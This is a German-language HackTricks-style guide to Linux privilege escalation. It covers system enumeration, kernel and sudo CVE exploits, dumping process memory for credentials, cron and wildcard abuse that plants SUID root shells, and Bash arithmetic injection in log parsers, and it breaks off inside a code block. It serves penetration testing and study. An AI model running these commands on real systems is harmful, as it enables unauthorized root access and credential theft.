# <span class="translation-source-anchor" id="linux-privilege-escalation"></span>Linux-Berechtigungseskalation

{{#include ../../../banners/hacktricks-training.md}}

Einen umfassenderen Hintergrund und historische Workflows zur Enumeration findest du in den unter „Referenzen“ aufgeführten Ressourcen von g0tmi1k, Payatu, SANS, LPE Workshop, Linux-Privilege-Escalation und linux-private-i.<sup>[[5]](#references)[[6]](#references)[[7]](#references)[[10]](#references)[[11]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="system-information"></span>Systeminformationen

### <span class="translation-source-anchor" id="os-info"></span>Betriebssysteminformationen

Beginnen wir damit, einige Informationen über das laufende Betriebssystem zu sammeln

```bash
(cat /proc/version || uname -a ) 2>/dev/null
lsb_release -a 2>/dev/null # old, not by default on many systems
cat /etc/os-release 2>/dev/null # universal on modern systems
```

### Pfad

Wenn du **Schreibberechtigungen für einen Ordner innerhalb der Variablen `PATH` hast** , kannst du möglicherweise einige Bibliotheken oder Binärdateien kapern:

```bash
echo $PATH
```

### <span class="translation-source-anchor" id="env-info"></span>Umgebungsinformationen

Gibt es interessante Informationen, Passwörter oder API-Schlüssel in den Umgebungsvariablen?

```bash
(env || set) 2>/dev/null
```

### Kernel-Exploits

Prüfe die Kernelversion und ob es einen Exploit gibt, mit dem sich Berechtigungen erweitern lassen.

Der Abschnitt [Kernel/LPE/CVE](../../main-system-information/kernel-lpe-cves/README.md) sammelt Fälle zur lokalen Rechteausweitung und verweist auf ausführlichere Beiträge zum Linux-Kernel im Bereich Binary Exploitation. Überprüfe den betroffenen Build und die Konfiguration, bevor du einen Fall testest.

```bash
cat /proc/version
uname -a
searchsploit "Linux Kernel"
```

Hier findest du eine gute Liste verwundbarer Kernel und bereits **kompilierte Exploits** : [https://github.com/lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits) und [ExploitDB-Sploits](https://gitlab.com/exploit-database/exploitdb-bin-sploits).<sup>[[12]](#references)</sup>\
Weitere Websites, auf denen du **kompilierte Exploits** findest: [https://github.com/bwbwbwbw/linux-exploit-binaries](https://github.com/bwbwbwbw/linux-exploit-binaries), [https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack](https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack)

So kannst du alle verwundbaren Kernelversionen von dieser Website extrahieren:

```bash
curl https://raw.githubusercontent.com/lucyoa/kernel-exploits/master/README.md 2>/dev/null | grep "Kernels: " | cut -d ":" -f 2 | cut -d "<" -f 1 | tr -d "," | tr ' ' '\n' | grep -v "^\d\.\d$" | sort -u -r | tr '\n' ' '
```

Tools, die bei der Suche nach Kernel-Exploits helfen können:

[linux-exploit-suggester.sh](https://github.com/mzet-/linux-exploit-suggester)\
[linux-exploit-suggester2.pl](https://github.com/jondonas/linux-exploit-suggester-2)\
[linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py) (auf dem Opfer ausführen, prüft nur Exploits für Kernel 2.x)

**Suche immer bei Google nach der Kernelversion**. Vielleicht wird deine Kernelversion in einem Kernel-Exploit erwähnt – so kannst du sicherstellen, dass dieser Exploit geeignet ist.

Zusätzliche Techniken zur Kernel-Ausnutzung:

{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/adreno-a7xx-sds-rb-priv-bypass-gpu-smmu-kernel-rw.md
{{#endref}}
{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/arm64-static-linear-map-kaslr-bypass.md
{{#endref}}

### CVE-2016-5195 (DirtyCow)

Linux-Berechtigungseskalation – Linux-Kernel <= 3.19.0-73.8

```bash
# make dirtycow stable
echo 0 > /proc/sys/vm/dirty_writeback_centisecs
g++ -Wall -pedantic -O2 -std=c++11 -pthread -o dcow 40847.cpp -lutil
https://github.com/dirtycow/dirtycow.github.io/wiki/PoCs
https://github.com/evait-security/ClickNRoot/blob/master/1/exploit.c
```

### Sudo-Version

Basierend auf den verwundbaren Sudo-Versionen, die hier aufgeführt sind:

```bash
searchsploit sudo
```

Mit diesem grep-Befehl können Sie prüfen, ob die sudo-Version verwundbar ist.

```bash
sudo -V | grep "Sudo ver" | grep "1\.[01234567]\.[0-9]\+\|1\.8\.1[0-9]\*\|1\.8\.2[01234567]"
```

### Sudo < 1.9.17p1

Upstream-Sudo **1.9.14 bis 1.9.17** ermöglicht es nicht privilegierten lokalen Benutzern, über die Option `--chroot` ihre Rechte bis zu root auszuweiten, wenn sudo `/etc/nsswitch.conf` aus einem benutzergesteuerten Verzeichnis lädt; upstream wurde dies in **1.9.17p1** behoben. Prüfen Sie alle ausführbaren Sudo-Binärdateien mit gesetztem root-setuid-Bit in den relevanten Pfaden, da `sudo -V` nur die Binärdatei meldet, die über `PATH` ausgewählt wird. Distributionspakete können die Fehlerbehebung zurückportieren, ohne die Versionszeichenfolge von upstream zu ändern. Prüfen Sie daher auch den Status des Pakets des Anbieters. Siehe den [Hinweis des Sudo-Maintainers](https://www.openwall.com/lists/oss-security/2025/06/30/3).<sup>[[28]](#references)[[29]](#references)</sup>

Hier ist ein [PoC](https://github.com/pr0v3rbs/CVE-2025-32463_chwoot), um diese [Schwachstelle](https://nvd.nist.gov/vuln/detail/CVE-2025-32463) auszunutzen. Bevor Sie den Exploit ausführen, vergewissern Sie sich, dass Ihre `sudo`-Version verwundbar ist und die Funktion `chroot` unterstützt.  

Weitere Informationen finden Sie im ursprünglichen [Hinweis zur Schwachstelle](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/).<sup>[[28]](#references)</sup>

### <span class="translation-source-anchor" id="sudo-host-based-rules-bypass-cve-2025-32462"></span>Umgehung hostbasierter Sudo-Regeln (CVE-2025-32462)

Upstream-Sudo **1.8.8 bis 1.9.17** kann hostbasierte sudoers-Regeln anhand des **vom Benutzer angegebenen Hostnamens** auswerten, der von `sudo -h <host>` stammt, statt anhand des **tatsächlichen Hostnamens**; upstream wurde dies in **1.9.17p1** behoben. Der Benutzer muss auf dem ausgewählten Host weiterhin einen passenden Eintrag in sudoers haben. Prüfen Sie neben der lokalen Richtlinie auch zurückportierte Korrekturen des Anbieters und alternative Sudo-Binärdateien. Siehe den [Hinweis des Sudo-Maintainers](https://www.openwall.com/lists/oss-security/2025/06/30/2).<sup>[[29]](#references)</sup>

Requirements:
- Verwundbare Sudo-Version
- Hostspezifische sudoers-Regeln (der Host ist weder der aktuelle Hostname noch `ALL`)

Beispiel für ein sudoers-Muster:

```
Host_Alias     SERVERS = devbox, prodbox
Host_Alias     PROD    = prodbox
alice          SERVERS, !PROD = NOPASSWD:ALL
```

Exploit durch Spoofing des erlaubten Hosts:

```bash
sudo -h devbox id
sudo -h devbox -i
```

Wenn die Auflösung des ausgewählten Namens blockiert, prüfen Sie, wie dieser Name auf dem Host aufgelöst wird. Dass ein Name in einem Protokoll oder einer Konfigurationsdatei auftaucht, bedeutet nicht, dass er aufgelöst werden kann. Änderungen an `/etc/hosts` erfordern normalerweise privilegierten Schreibzugriff.

#### sudo < v1.8.28

Diese [upstream-Umgehung der Runas-UID-Beschränkung](https://ubuntu.com/security/CVE-2019-14287) setzt eine wirksame sudo-Regel voraus, die einen Befehl als Benutzer `ALL` erlaubt, root jedoch ausschließt, etwa `(ALL, !root) /bin/bash`. Der aufrufende Benutzer muss außerdem berechtigt sein, diese Regel zu verwenden, einschließlich etwaiger Authentifizierungsanforderungen. Prüfen Sie den Hinweis zum installierten Paket: Anbieter haben die Fehlerbehebung in Versionen zurückportiert, deren angezeigte Upstream-Version weiterhin unter 1.8.28 liegt. Eine `!root`-Regel oder eine alte Version allein bestätigt nicht, dass das System betroffen ist. Testen Sie bei einer passiven Bestandsaufnahme keinen privilegierten Befehl.

```
sudo -u#-1 /bin/bash
```

### <span class="translation-source-anchor" id="dmesg-signature-verification-failed"></span>Signaturüberprüfung von Dmesg fehlgeschlagen

Sieh dir die **smasher2-Box von HTB** an: Dort findest du ein **Beispiel** dafür, wie diese Schwachstelle ausgenutzt werden könnte

```bash
dmesg 2>/dev/null | grep "signature"
```

### <span class="translation-source-anchor" id="more-system-enumeration"></span>Weitere Systemaufklärung

```bash
date 2>/dev/null #Date
(df -h || lsblk) #System stats
lscpu #CPU info
lpstat -a 2>/dev/null #Printers info
```

## <span class="translation-source-anchor" id="enumerate-possible-defenses"></span>Mögliche Schutzmechanismen ermitteln

### AppArmor

```bash
if [ `which aa-status 2>/dev/null` ]; then
    aa-status
  elif [ `which apparmor_status 2>/dev/null` ]; then
    apparmor_status
  elif [ `ls -d /etc/apparmor* 2>/dev/null` ]; then
    ls -d /etc/apparmor*
  else
    echo "Not found AppArmor"
fi
```

### Grsecurity

```bash
((uname -r | grep "\-grsec" >/dev/null 2>&1 || grep "grsecurity" /etc/sysctl.conf >/dev/null 2>&1) && echo "Yes" || echo "Not found grsecurity")
```

### PaX

```bash
(which paxctl-ng paxctl >/dev/null 2>&1 && echo "Yes" || echo "Not found PaX")
```

### Execshield

```bash
(grep "exec-shield" /etc/sysctl.conf || echo "Not found Execshield")
```

### SELinux

```bash
 (sestatus 2>/dev/null || echo "Not found sestatus")
```

### ASLR

```bash
cat /proc/sys/kernel/randomize_va_space 2>/dev/null
#If 0, not enabled
```

## <span class="translation-source-anchor" id="container-breakout"></span>Container-Ausbruch

Wenn du dich in einem Container befindest, beginne mit dem folgenden Abschnitt zur Containersicherheit und wechsle anschließend zu den Seiten über Angriffe auf die jeweilige Laufzeitumgebung:


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="drives"></span>Laufwerke

Prüfe **was eingehängt und ausgehängt ist**, wo und warum. Wenn etwas ausgehängt ist, könntest du versuchen, es einzuhängen und nach privaten Informationen zu suchen

```bash
ls /dev 2>/dev/null | grep -i "sd"
cat /etc/fstab 2>/dev/null | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null
#Check if credentials in fstab
grep -E "(user|username|login|pass|password|pw|credentials)[=:]" /etc/fstab /etc/mtab 2>/dev/null
```

## <span class="translation-source-anchor" id="useful-software"></span>Nützliche Software

Nützliche Binärdateien ermitteln

```bash
which nmap aws nc ncat netcat nc.traditional wget curl ping gcc g++ make gdb base64 socat python python2 python3 python2.7 python2.6 python3.6 python3.7 perl php ruby xterm doas sudo fetch docker lxc ctr runc rkt kubectl 2>/dev/null
```

Prüfe außerdem, ob **ein Compiler installiert ist**. Das ist nützlich, wenn du einen Kernel-Exploit verwenden musst, denn es wird empfohlen, ihn auf dem Rechner zu kompilieren, auf dem du ihn einsetzen willst (oder auf einem ähnlichen)

```bash
(dpkg --list 2>/dev/null | grep "compiler" | grep -v "decompiler\|lib" 2>/dev/null || yum list installed 'gcc*' 2>/dev/null | grep gcc 2>/dev/null; which gcc g++ 2>/dev/null || locate -r "/gcc[0-9\.-]\+$" 2>/dev/null | grep -v "/doc/")
```

### <span class="translation-source-anchor" id="vulnerable-software-installed"></span>Installierte anfällige Software

Prüfe die **Versionen der installierten Pakete und Dienste**. Vielleicht ist eine veraltete Nagios-Version installiert (zum Beispiel), die sich zur Rechteausweitung ausnutzen lässt …\
Es empfiehlt sich, die Versionen der verdächtigsten installierten Software manuell zu überprüfen.

```bash
dpkg -l #Debian
rpm -qa #Centos
```

Wenn du SSH-Zugriff auf den Rechner hast, kannst du auch **OpenVAS** verwenden, um auf veraltete und anfällige Software zu prüfen, die auf dem Rechner installiert ist.

> [!NOTE] > _Beachte, dass diese Befehle sehr viele Informationen anzeigen, von denen die meisten nutzlos sind. Daher empfiehlt sich der Einsatz von Anwendungen wie OpenVAS oder ähnlichen Tools, die prüfen, ob eine installierte Softwareversion für bekannte Exploits anfällig ist_

## <span class="translation-source-anchor" id="processes"></span>Prozesse

Sieh dir an, **welche Prozesse** ausgeführt werden, und prüfe, ob ein Prozess **mehr Berechtigungen hat, als er haben sollte** (etwa Tomcat, das als Root ausgeführt wird).

```bash
ps aux
ps -ef
top -n 1
```

Prüfe immer, ob [**Electron-/CEF-/Chromium-Debugger** ausgeführt werden. Du könntest sie zur Rechteausweitung missbrauchen](../../software-information/electron-cef-chromium-debugger-abuse.md). **Linpeas** erkennt diese, indem es den Parameter `--inspect` in der Befehlszeile des Prozesses prüft.\
Prüfen Sie auch **Ihre Berechtigungen für die Prozess-Binärdateien** – vielleicht können Sie eine davon überschreiben.

### <span class="translation-source-anchor" id="cross-user-parent-child-chains"></span>Übergreifende Eltern-Kind-Prozessketten verschiedener Benutzer

Ein Kindprozess, der unter einem **anderen Benutzer** als sein Elternprozess läuft, ist nicht automatisch bösartig, aber ein nützliches **Signal für die Triage**. Manche Wechsel sind zu erwarten (`root` startet einen Dienstbenutzer, Anmeldemanager erzeugen Sitzungsprozesse), aber ungewöhnliche Ketten können Wrapper, Debug-Hilfsprogramme, Persistenz oder schwache Vertrauensgrenzen zur Laufzeit aufdecken.

Kurze Prüfung:

```bash
ps -eo pid,ppid,user,comm,args --sort=ppid
pstree -alp
```

Wenn Sie eine überraschende Kette finden, prüfen Sie die Befehlszeile des Elternprozesses und alle Dateien, die sein Verhalten beeinflussen (`config`, `EnvironmentFile`, Hilfsskripte, Arbeitsverzeichnis, beschreibbare Argumente). Bei mehreren realen Pfaden zur Rechteausweitung war der Kindprozess selbst nicht beschreibbar, wohl aber die **vom Elternprozess gesteuerte Konfiguration** oder die Hilfskette.

### <span class="translation-source-anchor" id="deleted-executables-and-deleted-open-files"></span>Gelöschte ausführbare Dateien und gelöschte, noch geöffnete Dateien

Laufzeitartefakte sind oft auch **nach dem Löschen** noch zugänglich. Das ist sowohl für die Rechteausweitung nützlich als auch für die Wiederherstellung von Beweisen aus einem Prozess, der bereits sensible Dateien geöffnet hat.

Nach gelöschten ausführbaren Dateien suchen:

```bash
pid=<PID>
ls -l /proc/$pid/exe
readlink /proc/$pid/exe
tr '\0' ' ' </proc/$pid/cmdline; echo
```

Wenn `/proc/<PID>/exe` auf `(deleted)` verweist, führt der Prozess weiterhin das alte Binärabbild aus dem Arbeitsspeicher aus. Das ist ein starker Anlass für weitere Untersuchungen, denn:

- die entfernte ausführbare Datei kann interessante Zeichenfolgen oder Zugangsdaten enthalten
- der laufende Prozess kann weiterhin nützliche Dateideskriptoren bereitstellen
- eine gelöschte Datei mit erweiterten Berechtigungen kann auf eine kürzlich erfolgte Manipulation oder einen Bereinigungsversuch hindeuten

Alle gelöschten, noch geöffneten Dateien erfassen:

```bash
lsof +L1
```

Wenn Sie einen interessanten Deskriptor finden, stellen Sie die Datei direkt wieder her:

```bash
ls -l /proc/<PID>/fd
cat /proc/<PID>/fd/<FD>
```

Das ist besonders wertvoll, wenn ein Prozess noch eine gelöschte vertrauliche Datei, ein Skript, einen Datenbankexport oder eine Flag-Datei geöffnet hat.

### <span class="translation-source-anchor" id="process-monitoring"></span>Prozessüberwachung

Sie können Tools wie [**pspy**](https://github.com/DominicBreuker/pspy) zur Prozessüberwachung verwenden. Damit lassen sich häufig ausgeführte anfällige Prozesse oder Prozesse identifizieren, die ausgeführt werden, sobald bestimmte Voraussetzungen erfüllt sind.

#### <span class="translation-source-anchor" id="linux-procmon-under-sudo"></span>Linux ProcMon mit sudo

[ProcMon für Linux](https://github.com/microsoft/ProcMon-for-Linux) kann ausgewählte Prozesse und Systemaufrufe nachverfolgen und einen SQLite-Trace speichern. Wenn `sudo -l` einen uneingeschränkten, mit Root-Rechten ausführbaren Befehl `procmon` erlaubt, sollten Sie prüfen, ob damit Eingaben oder Ausgaben des Prozesses eines anderen Benutzers beobachtet werden könnten. Die Berechtigung ist lediglich ein Ansatzpunkt für die Prüfung: Unterstützung für Tracer, die geltende Richtlinie und die Aktivität eines geeigneten Prozesses spielen ebenfalls eine Rolle. Trace-Dateien können Geheimnisse enthalten. Prüfen Sie daher autorisierte Exporte sorgfältig und vermeiden Sie die Erfassung nicht zugehöriger Prozesse.

### <span class="translation-source-anchor" id="process-memory"></span>Prozessspeicher

Einige Serverdienste speichern **Anmeldedaten unverschlüsselt im Arbeitsspeicher**.\
Normalerweise benötigen Sie **Root-Rechte** , um den Arbeitsspeicher von Prozessen anderer Benutzer zu lesen. Daher ist dies in der Regel besonders nützlich, wenn Sie bereits Root-Rechte haben und weitere Anmeldedaten finden möchten.\
Beachten Sie jedoch: **Als normaler Benutzer können Sie den Arbeitsspeicher der Prozesse lesen, die Ihnen gehören**.

> [!WARNING]
> Beachten Sie, dass die meisten Computer heutzutage **ptrace standardmäßig nicht zulassen** . Das bedeutet, dass Sie keine anderen Prozesse Ihres unprivilegierten Benutzers auslesen können.
>
> Die Datei _**/proc/sys/kernel/yama/ptrace_scope**_ steuert den Zugriff über ptrace:
>
> - **kernel.yama.ptrace_scope = 0**: Alle Prozesse können debuggt werden, sofern sie dieselbe UID haben. So funktionierte ptrace ursprünglich.
> - **kernel.yama.ptrace_scope = 1**: Nur ein Elternprozess kann debuggt werden.
> - **kernel.yama.ptrace_scope = 2**: Nur Administratoren dürfen ptrace verwenden, da dafür die Fähigkeit CAP_SYS_PTRACE erforderlich ist.
> - **kernel.yama.ptrace_scope = 3**: Mit ptrace dürfen keine Prozesse überwacht werden. Nach dem Setzen ist ein Neustart erforderlich, um ptrace wieder zu aktivieren.

Ein Prozess mit derselben UID, der einen Passworttresor kurzzeitig entsperrt, kann eine separate Grenze für Anmeldedaten darstellen. Wenn Tracing zulässig ist, kann ein aktiver, auslesbarer Prozess das Tresorpasswort über seine Eingabe-Systemaufrufe oder den Arbeitsspeicher preisgeben, obwohl die verschlüsselte Tresordatei selbst geschützt bleibt. `ptrace_scope=0` ist nur eine Voraussetzung: Auch passende Anmeldedaten, die Auslesbarkeit des Zielprozesses, andere Linux-Sicherheitsmodule und die Lebensdauer des Prozesses spielen eine Rolle. Ob sich ein Eintrag im Tresor für die Anmeldung als Unix-Root verwenden lässt, muss gesondert geprüft werden. Bei der routinemäßigen Auflistung sollten die Richtlinie sowie mögliche Prozess- oder Tresorpfade gemeldet werden, nicht jedoch Eingaben erfasst oder Geheimnisse ausgegeben werden. Siehe die [Yama-Dokumentation des Kernels](https://cdn.kernel.org/doc/html/latest/admin-guide/LSM/Yama.html) und die [Zugriffsprüfungen für ptrace](https://man7.org/linux/man-pages/man2/ptrace.2.html).

#### GDB

Wenn Sie beispielsweise Zugriff auf den Arbeitsspeicher eines FTP-Dienstes haben, können Sie den Heap abrufen und darin nach Anmeldedaten suchen.

```bash
gdb -p <FTP_PROCESS_PID>
(gdb) info proc mappings
(gdb) q
(gdb) dump memory /tmp/mem_ftp <START_HEAD> <END_HEAD>
(gdb) q
strings /tmp/mem_ftp #User and password
```

#### <span class="translation-source-anchor" id="gdb-script"></span>GDB-Skript

```bash:dump-memory.sh
#!/bin/bash
#./dump-memory.sh <PID>
grep rw-p /proc/$1/maps \
    | sed -n 's/^\([0-9a-f]*\)-\([0-9a-f]*\) .*$/\1 \2/p' \
    | while read start stop; do \
    gdb --batch --pid $1 -ex \
    "dump memory $1-$start-$stop.dump 0x$start 0x$stop"; \
done
```

#### <span class="translation-source-anchor" id="procpidmaps--procpidmem"></span>/proc/$pid/maps und /proc/$pid/mem

Für eine bestimmte Prozess-ID zeigt **maps, wie der Arbeitsspeicher im virtuellen Adressraum des Prozesses abgebildet ist** ; außerdem werden die **Berechtigungen der einzelnen abgebildeten Bereiche** angezeigt. Die Pseudodatei **mem** **gibt den Arbeitsspeicher des Prozesses selbst frei**. Aus der Datei **maps** erfahren wir, welche **Speicherbereiche lesbar sind** und welche Offsets sie haben. Mithilfe dieser Informationen **positionieren wir uns in der mem-Datei und schreiben alle lesbaren Bereiche in eine Datei** .

```bash
procdump()
(
    cat /proc/$1/maps | grep -Fv ".so" | grep " 0 " | awk '{print $1}' | ( IFS="-"
    while read a b; do
        dd if=/proc/$1/mem bs=$( getconf PAGESIZE ) iflag=skip_bytes,count_bytes \
           skip=$(( 0x$a )) count=$(( 0x$b - 0x$a )) of="$1_mem_$a.bin"
    done )
    cat $1*.bin > $1.dump
    rm $1*.bin
)
```

#### /dev/mem

`/dev/mem` ermöglicht den Zugriff auf den **physischen** Speicher des Systems, nicht auf den virtuellen Speicher. Auf den virtuellen Adressraum des Kernels kann über /dev/kmem zugegriffen werden.\
In der Regel ist `/dev/mem` nur für **root** und die Gruppe **kmem** lesbar.

```
strings /dev/mem -n10 | grep -i PASS
```

### <span class="translation-source-anchor" id="procdump-for-linux"></span>ProcDump für Linux

ProcDump ist eine Linux-Neuauflage des klassischen ProcDump-Tools aus der Sysinternals-Toolsuite für Windows. Holen Sie es sich unter [https://github.com/Sysinternals/ProcDump-for-Linux](https://github.com/Sysinternals/ProcDump-for-Linux)

```
procdump -p 1714

ProcDump v1.2 - Sysinternals process dump utility
Copyright (C) 2020 Microsoft Corporation. All rights reserved. Licensed under the MIT license.
Mark Russinovich, Mario Hewardt, John Salem, Javid Habibi
Monitors a process and writes a dump file when the process meets the
specified criteria.

Process:		sleep (1714)
CPU Threshold:		n/a
Commit Threshold:	n/a
Thread Threshold:		n/a
File descriptor Threshold:		n/a
Signal:		n/a
Polling interval (ms):	1000
Threshold (s):	10
Number of Dumps:	1
Output directory for core dumps:	.

Press Ctrl-C to end monitoring without terminating the process.

[20:20:58 - WARN]: Procdump not running with elevated credentials. If your uid does not match the uid of the target process procdump will not be able to capture memory dumps
[20:20:58 - INFO]: Timed:
[20:21:00 - INFO]: Core dump 0 generated: ./sleep_time_2021-11-03_20:20:58.1714
```

### <span class="translation-source-anchor" id="tools"></span>Werkzeuge

Um den Speicher eines Prozesses auszulesen, können Sie Folgendes verwenden:

- [**https://github.com/Sysinternals/ProcDump-for-Linux**](https://github.com/Sysinternals/ProcDump-for-Linux)
- [**https://github.com/hajzer/bash-memory-dump**](https://github.com/hajzer/bash-memory-dump) (root) – \_Sie können die Root-Anforderungen manuell entfernen und den Prozess auslesen, der Ihnen gehört.
- Skript A.5 aus [**https://www.delaat.net/rp/2016-2017/p97/report.pdf**](https://www.delaat.net/rp/2016-2017/p97/report.pdf) (root erforderlich)

### <span class="translation-source-anchor" id="credentials-from-process-memory"></span>Anmeldedaten aus dem Prozessspeicher

#### <span class="translation-source-anchor" id="manual-example"></span>Manuelles Beispiel

Wenn Sie feststellen, dass der Authentifizierungsprozess ausgeführt wird:

```bash
ps -ef | grep "authenticator"
root      2027  2025  0 11:46 ?        00:00:00 authenticator
```

Sie können den Prozess auslesen (siehe vorherige Abschnitte zu verschiedenen Möglichkeiten, den Speicher eines Prozesses auszulesen) und im Speicher nach Anmeldedaten suchen:

```bash
./dump-memory.sh 2027
strings *.dump | grep -i password
```

#### mimipenguin

Das Tool [**https://github.com/huntergregal/mimipenguin**](https://github.com/huntergregal/mimipenguin) wird **Anmeldedaten im Klartext aus dem Speicher stehlen** sowie aus einigen **bekannten Dateien**. Damit es ordnungsgemäß funktioniert, sind Root-Rechte erforderlich.

| Funktion                                           | Prozessname         |
| ------------------------------------------------- | -------------------- |
| GDM-Passwort (Kali Desktop, Debian Desktop)       | gdm-password         |
| Gnome-Keyring (Ubuntu Desktop, ArchLinux Desktop) | gnome-keyring-daemon |
| LightDM (Ubuntu-Desktop)                          | lightdm              |
| VSFTPd (aktive FTP-Verbindungen)                   | vsftpd               |
| Apache2 (aktive HTTP-Basic-Auth-Sitzungen)         | apache2              |
| OpenSSH (aktive SSH-Sitzungen – sudo-Nutzung)        | sshd:                |

#### <span class="translation-source-anchor" id="search-regexestruffleproc"></span>Such-Regexe/[truffleproc](https://github.com/controlplaneio/truffleproc)

```bash
# un truffleproc.sh against your current Bash shell (e.g. $$)
./truffleproc.sh $$
# coredumping pid 6174
Reading symbols from od...
Reading symbols from /usr/lib/systemd/systemd...
Reading symbols from /lib/systemd/libsystemd-shared-247.so...
Reading symbols from /lib/x86_64-linux-gnu/librt.so.1...
[...]
# extracting strings to /tmp/tmp.o6HV0Pl3fe
# finding secrets
# results in /tmp/tmp.o6HV0Pl3fe/results.txt
```

## <span class="translation-source-anchor" id="scheduledcron-jobs"></span>Geplante/Cronjobs

### <span class="translation-source-anchor" id="crontab-ui-alseambusher-running-as-root--web-based-scheduler-privesc"></span>Crontab UI (alseambusher) mit Root-Rechten – webbasierte Scheduler-Eskalation

Wenn ein webbasiertes „Crontab UI“-Panel (alseambusher/crontab-ui) mit Root-Rechten läuft und nur an die Loopback-Schnittstelle gebunden ist, können Sie es dennoch per SSH-Portweiterleitung erreichen und einen privilegierten Job zur Rechteausweitung erstellen.<sup>[[1]](#references)[[4]](#references)</sup>

Typischer Ablauf
- Ermitteln Sie den nur an Loopback gebundenen Port (z. B. 127.0.0.1:8000) und den Basic-Auth-Realm mit `ss -ntlp` / `curl -v localhost:8000`
- Suchen Sie in betrieblichen Artefakten nach Zugangsdaten:
  - Backups/Skripte mit `zip -P <password>`
  - systemd-Unit mit `Environment="BASIC_AUTH_USER=..."`, `Environment="BASIC_AUTH_PWD=..."`
- Tunnel einrichten und anmelden:
```bash
ssh -L 9001:localhost:8000 user@target
# browse http://localhost:9001 and authenticate
```
- Erstellen Sie einen Job mit hohen Rechten und führen Sie ihn sofort aus (legt eine SUID-Shell an):
```bash
# Name: escalate
# Command:
cp /bin/bash /tmp/rootshell && chmod 6777 /tmp/rootshell
```
- Verwende sie:
```bash
/tmp/rootshell -p   # root shell
```

Härtung
- Führen Sie Crontab UI nicht mit Root-Rechten aus; verwenden Sie stattdessen einen dedizierten Benutzer mit minimalen Berechtigungen
- Binden Sie den Dienst an localhost und beschränken Sie den Zugriff zusätzlich per Firewall/VPN; verwenden Sie Passwörter nicht wieder
- Betten Sie keine Geheimnisse in Unit-Dateien ein; verwenden Sie Secret Stores oder eine nur für Root lesbare EnvironmentFile
- Aktivieren Sie Audit-Protokollierung für bedarfsgesteuerte Jobausführungen

Prüfen Sie, ob ein geplanter Job verwundbar ist. Vielleicht können Sie ausnutzen, dass ein Skript mit Root-Rechten ausgeführt wird (Wildcard-Schwachstelle? Können Sie Dateien ändern, die Root verwendet? Symlinks verwenden? Bestimmte Dateien in dem Verzeichnis erstellen, das Root verwendet?).

```bash
crontab -l
ls -al /etc/cron* /etc/at*
cat /etc/cron* /etc/at* /etc/anacrontab /var/spool/cron/crontabs/root 2>/dev/null | grep -v "^#"
```

Falls `run-parts` verwendet wird, prüfen Sie, welche Namen tatsächlich ausgeführt werden:

```bash
run-parts --test /etc/cron.hourly
run-parts --test /etc/cron.daily
```

So vermeiden Sie falsch positive Ergebnisse. Ein beschreibbares periodisches Verzeichnis ist nur dann nützlich, wenn der Dateiname Ihrer Payload den lokalen Regeln von `run-parts` entspricht.

### <span class="translation-source-anchor" id="cron-path"></span>Cron-Pfad

Zum Beispiel finden Sie in _/etc/crontab_ den PATH: _PATH=**/home/user**:/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin_

(_Beachten Sie, dass der Benutzer „user“ Schreibrechte für /home/user hat_)

Wenn der Root-Benutzer in dieser Crontab versucht, einen Befehl oder ein Skript auszuführen, ohne den Pfad festzulegen. Zum Beispiel: _\* \* \* \* root overwrite.sh_\
Dann können Sie sich mit Folgendem eine Root-Shell verschaffen:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/user/overwrite.sh
#Wait cron job to be executed
/tmp/bash -p #The effective uid and gid to be set to the real uid and gid
```

### <span class="translation-source-anchor" id="cron-using-a-script-with-a-wildcard-wildcard-injection"></span>Cron: Skript mit einem Platzhalter verwenden (Wildcard Injection)

Wenn ein von Root ausgeführtes Skript ein „\*“ innerhalb eines Befehls enthält, könntest du das ausnutzen, um unerwartete Dinge zu bewirken (z. B. eine Rechteausweitung). Beispiel:

```bash
rsync -a *.sh rsync://host.back/src/rbd #You can create a file called "-e sh myscript.sh" so the script will execute our script
```

**Wenn dem Platzhalter ein Pfad vorangestellt ist, etwa** _**/some/path/\***_ **, ist es nicht anfällig (auch** _./\*_ **ist es nicht).**

Auf der folgenden Seite finden Sie weitere Tricks zum Ausnutzen von Platzhaltern:


{{#ref}}
../../interesting-files-permissions/wildcards-spare-tricks.md
{{#endref}}


### <span class="translation-source-anchor" id="bash-arithmetic-expansion-injection-in-cron-log-parsers"></span>Bash-Arithmetik-Expansion-Injection in Cron-Log-Parsern

Bash-Arithmetik kann nicht vertrauenswürdigen Text als Ausdruck interpretieren. In betroffenen Bash-Kontexten kann ein Array-Index innerhalb dieses Ausdrucks eine Befehlssubstitution auswerten. Wenn ein privilegierter Cron-/Parser-Prozess vom Angreifer kontrollierten Logtext in einen solchen arithmetischen Vergleich einsetzt, kann die Substitution mit der Identität des Parsers ausgeführt werden.<sup>[[22]](#references)</sup> Dies hängt vom genauen Bash-Ausdruck und der Version ab; Eine alleinstehende Zeichenfolge `$(...)0` in einer expandierten Variablen ist für sich genommen kein verlässlicher Nachweis einer erneuten Auswertung.

Die Eingabe kann auch aus Dateimetadaten oder einem anderen Feld stammen, das aus einem für Benutzer beschreibbaren Speicherort gelesen wird. Beispielsweise führt ein privilegiertes Bereinigungsskript, das das `Producer`-Tag eines Bildes ausliest und mit `[[ "$producer" -eq "expected" ]]` vergleicht, einen arithmetischen Vergleich durch, obwohl die Variable in Anführungszeichen steht. Ermitteln Sie die Identität, unter der der geplante Vorgang läuft, welche Dateien das Tag liefern können, welche Verarbeitungsschritte vor dem Vergleich stattfinden und wie sich Bash genau verhält. Verwenden Sie für Textbezeichnungen einen Zeichenfolgenvergleich und validieren Sie Zahlen als Dezimalziffern, bevor Sie arithmetische Operationen ausführen. Siehe die [Bash-Arithmetikregeln](https://www.gnu.org/software/bash/manual/html_node/Shell-Arithmetic.html).

- Typisches verwundbares Muster:
  ```bash
  #!/bin/bash
  # Example: parse a log and "sum" a count field coming from the log
  while IFS=',' read -r ts user count rest; do
      # count is untrusted if the log is attacker-controlled
      (( total += count ))     # or: let "n=$count"
